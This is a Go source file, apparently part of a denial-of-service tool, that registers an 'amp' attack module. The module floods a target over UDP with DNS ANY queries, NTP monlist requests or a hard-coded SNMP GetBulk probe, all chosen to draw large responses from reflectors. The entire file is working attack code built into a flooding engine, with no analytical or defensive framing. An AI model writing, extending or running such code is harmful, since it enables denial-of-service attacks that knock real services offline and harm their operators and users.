package methods

import (
	"encoding/hex"
	"fmt"
	"strings"
	"sync"

	"dengine/internal/engine"
	"dengine/internal/netutil"
)

// 43-byte SNMPv1 payload (community "public") used for reflection probes.
var snmpProbe, _ = hex.DecodeString("302602010004067075626c6963a0190204034f5a88020100020100020100300b300906052b060102010500")

func init() {
	engine.Register("amp", false, func() engine.Attacker { return &AmpFlood{} })
}

// AmpFlood sends UDP requests that elicit larger responses from reflectors
// (DNS ANY, NTP monlist, SNMP).
type AmpFlood struct {
	pool   *udpPool
	mode   string
	domain string
	once   sync.Once
}

func (a *AmpFlood) Setup(cfg *engine.Config) error {
	a.mode = strings.ToLower(cfg.StringOpt("mode", "dns"))
	port := cfg.Port
	switch a.mode {
	case "dns":
		if port == 0 {
			port = 53
		}
	case "ntp":
		if port == 0 {
			port = 123
		}
	case "snmp":
		if port == 0 {
			port = 161
		}
	default:
		return fmt.Errorf("unknown amp mode %q (expected dns, ntp or snmp)", a.mode)
	}
	a.domain = cfg.StringOpt("domain", cfg.Target)
	addr, err := resolveUDP(cfg.Target, port)
	if err != nil {
		return err
	}
	a.pool = newUDPPool(addr)
	return nil
}

func (a *AmpFlood) payload() []byte {
	switch a.mode {
	case "ntp":
		// NTP mode 7 (monlist) request, 12 bytes.
		return []byte{0x17, 0x00, 0x03, 0x2a, 0, 0, 0, 0, 0, 0, 0, 0}
	case "snmp":
		return snmpProbe
	default:
		// DNS ANY query (QTYPE 255).
		return netutil.BuildDNSQuery(a.domain, 255)
	}
}

func (a *AmpFlood) Strike(wid int) (int, error) {
	return a.pool.send(wid, a.payload())
}

func (a *AmpFlood) Close() {
	a.once.Do(func() {
		if a.pool != nil {
			a.pool.close()
		}
	})
}
